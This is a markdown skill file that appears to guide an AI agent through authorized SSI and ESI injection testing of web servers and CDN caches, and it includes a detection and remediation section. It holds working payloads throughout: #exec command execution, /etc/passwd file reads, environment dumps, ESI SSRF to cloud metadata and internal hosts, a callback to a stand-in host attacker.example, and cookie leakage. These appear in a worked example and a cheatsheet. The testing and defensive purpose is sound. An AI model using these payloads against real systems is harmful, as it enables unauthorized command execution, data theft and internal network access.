---
name: offensive-ssi-injection
description: Server-Side Includes (SSI) and Edge-Side Includes (ESI) injection testing against web servers and reverse proxies/CDNs that process include directives in pages. Covers SSI directive injection using #exec (command execution), #include (file disclosure), and #echo/#printenv/#config (environment and variable leakage), across both reflected and stored injection points, with handler and extension fingerprinting (.shtml/.stm). Also covers ESI injection (<esi:include>) that turns a reflected sink into SSRF through a caching proxy such as Varnish, Squid, or Akamai-style edge, plus ESI variable leakage. Use this when a classic Apache or Nginx-fronted app reflects input into pages, when .shtml/.stm handlers are present, or when a CDN/edge cache sits in front of the app. Trigger terms: SSI injection, server-side includes, ESI injection, edge-side includes, #exec injection, shtml injection.
---

# Offensive SSI / ESI Injection

Server-Side Includes are directives the web server evaluates while rendering a page — `<!--#exec cmd="..." -->`, `<!--#include file="..." -->`, `<!--#echo var="..." -->`. If user input is reflected into a page that the server parses for SSI, you can inject directives that run commands, read files, or leak environment variables. Edge-Side Includes (ESI) are the same idea at the caching/proxy layer: `<esi:include src="...">` is resolved by a CDN or reverse proxy, turning a reflected injection into SSRF or content splicing. Both are underrepresented in modern testing precisely because they live at the server/edge, not the app — which is exactly why they are worth a dedicated pass.

## Quick Workflow

1. **Fingerprint SSI handling.** Look for `.shtml`/`.stm`/`.shtm`, Apache `mod_include`, or `Options +Includes`. Reflected input into a server-parsed page is the prerequisite.
2. **Inject a benign directive** (`#echo`) first — a printed date/variable confirms evaluation without side effects.
3. **Escalate** to `#exec`/`#include` only within authorized scope (command exec and file read are high impact).
4. **For edge caches**, test ESI (`<esi:include>`, `<esi:vars>`) and watch for proxy-side resolution → SSRF.
5. **Check stored sinks** (profile fields, logs rendered through SSI) for persistence.
6. **Record the exact directive**; disabling `#exec`/parsing is the fix, and the directive syntax is the detection key.

## SSI Directives

Start with the non-destructive echo to prove the server parses includes:

```html
<!--#echo var="DATE_LOCAL" -->
<!--#echo var="DOCUMENT_NAME" -->
<!--#printenv -->
```

If the directive is replaced by a date, filename, or environment dump, SSI is live. Escalate carefully:

```html
<!--#include file="index.shtml" -->       <!-- include within docroot -->
<!--#include virtual="/etc/passwd" -->      <!-- path/virtual include -->
<!--#exec cmd="id" -->                        <!-- command execution (mod_include + exec) -->
<!--#config errmsg="injected" -->
```

`#exec cmd` is the RCE ceiling and is often disabled (`IncludesNOEXEC`); `#include virtual`/`file` and `#echo`/`#printenv` frequently remain and still yield file read and environment/secret leakage.

## ESI Injection (edge / CDN)

When a caching proxy processes ESI, reflected markup you control is resolved **by the proxy**, not the browser — so `src` fetches happen from the edge node's network position.

```html
<esi:include src="http://169.254.169.254/latest/meta-data/" />   <!-- SSRF to metadata -->
<esi:include src="http://internal-only/" />                       <!-- internal reach -->
<esi:vars>$(HTTP_COOKIE)</esi:vars>                                <!-- leak request vars -->
<esi:include src="http://attacker.example/" />                         <!-- OOB confirmation -->
```

Detection of ESI support: inject `<esi:include src="...">` to an OOB listener; a request arriving **from the CDN/proxy IP** confirms edge resolution. Some stacks also honor `<esi:assign>`/`<esi:vars>` for reflected XSS that survives caching.

## Fingerprinting

- Handlers/extensions: `.shtml`, `.stm`, `.shtm`; `Server: Apache` with `mod_include`.
- `Surrogate-Control: content="ESI/1.0"` or `X-Cache`/`Via` headers naming Varnish/Squid/edge providers suggest an ESI-capable proxy.
- A reflected `<` that is **not** HTML-encoded in a server-parsed page is the common prerequisite for both.

## Framework-Specific Sinks

SSI/ESI lives at the server/edge, so the "sink" is a server config that parses includes over reflected content:

- **Apache `mod_include`:** `Options +Includes` (or `+IncludesNOEXEC`) with `AddOutputFilter INCLUDES .shtml` (or `XBitHack on`). `#exec` needs `Includes` without `NOEXEC`; `#include virtual`/`file` and `#printenv` survive `NOEXEC`.
- **Nginx SSI module:** `ssi on;` in a `location`, commonly on proxied/upstream content — the directive is evaluated by nginx even if the origin is an app server.
- **Lighttpd `mod_ssi`**, and IIS server-side includes (`.stm`/`.shtm`/`.shtml`).
- **ESI (edge):** Varnish (`esi;` in VCL `sub vcl_backend_response`), Squid, Fastly, Oracle/Apache Traffic Server, and Akamai-style edge. The `Surrogate-Control: content="ESI/1.0"` response header (or the app sending `Surrogate-Capability`) is the capability tell.

The common prerequisite everywhere: user input reflected into a page the server/edge then parses, without HTML-encoding `<`.

## Worked Example

Target: an Apache app with `.shtml` search results reflecting the `q` parameter into the page, `Options +Includes`.

Confirm parsing with a benign echo:

```http
GET /search.shtml?q=<!--%23echo%20var="DATE_LOCAL"%20--> HTTP/1.1
Host: target.example
```
```http
HTTP/1.1 200 OK
Content-Type: text/html

<h2>Results for: Tuesday, 22-Dec-2026 14:03:11 EST</h2>
```

The `#echo` directive was replaced by the server's local date, proving SSI evaluation (not reflected text). Escalate to a file read:

```http
GET /search.shtml?q=<!--%23include%20virtual="/etc/passwd"%20--> HTTP/1.1
Host: target.example
```
```http
HTTP/1.1 200 OK

<h2>Results for: root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin ...</h2>
```

File contents in the response confirm `#include` is live. If `#exec` is enabled, `<!--#exec cmd="id" -->` would return `uid=...`; treat command execution as high severity and run it only within authorized scope. Record the echo confirmation plus one escalation as evidence.

## Detection / Defender View

The directive grammar is distinctive and almost never appears in legitimate input.

**Request-side markers (attack-payload signal):**
- SSI directives in parameters: `<!--#exec`, `<!--#include`, `<!--#echo`, `<!--#printenv`, `<!--#config`.
- ESI tags in input: `<esi:include`, `<esi:vars`, `<esi:assign`, `<esi:inline`.
- Reflected `<!--#` or `<esi:` sequences surviving into a response body.

**Response-side markers (review-tier, effects only):**
- Evaluated output where a directive was sent: a filename/date replacing `#echo`, an environment dump from `#printenv`, command output (`uid=`) replacing `#exec`, or `/etc/passwd` content from `#include`.
- For ESI: an OOB callback originating from the proxy/CDN IP, or internal/metadata content spliced into a cached response.
- Surrogate/cache headers (`Surrogate-Control: content="ESI/1.0"`) as a capability indicator, not a finding on their own.

**Defender fix:** disable `#exec` (`Options IncludesNOEXEC`) or SSI entirely where unneeded, HTML-encode all reflected input, don't parse user-influenced pages for includes, and on the edge disable ESI for untrusted content or strip `<esi:` from origin responses that can carry user input.

## Engagement Cheatsheet

| Goal | Payload | Notes |
|---|---|---|
| Confirm SSI | `<!--#echo var="DATE_LOCAL" -->` | Prints date if parsed |
| Env leak | `<!--#printenv -->` | Secrets in env |
| File read | `<!--#include virtual="/etc/passwd" -->` | Often enabled |
| Command exec | `<!--#exec cmd="id" -->` | High impact; scope it |
| ESI support | `<esi:include src="http://OOB/" />` | Callback from CDN IP |
| ESI SSRF | `<esi:include src="http://169.254.169.254/" />` | Metadata reach |
| Var leak | `<esi:vars>$(HTTP_COOKIE)</esi:vars>` | Request var disclosure |

## Key References

- OWASP WSTG — Testing for SSI Injection; OWASP guidance on Edge-Side Includes.
- Apache `mod_include` documentation (`Options +Includes` / `IncludesNOEXEC`).
- GoSecure / Louis Dion-Marcil, "Beyond the Edge: How to Secure SSRF with ESI" (ESI injection research).
- CWE-97: Improper Neutralization of Server-Side Includes.

---
*Contributed by [Nullifidian](https://github.com/Nullifidian).*
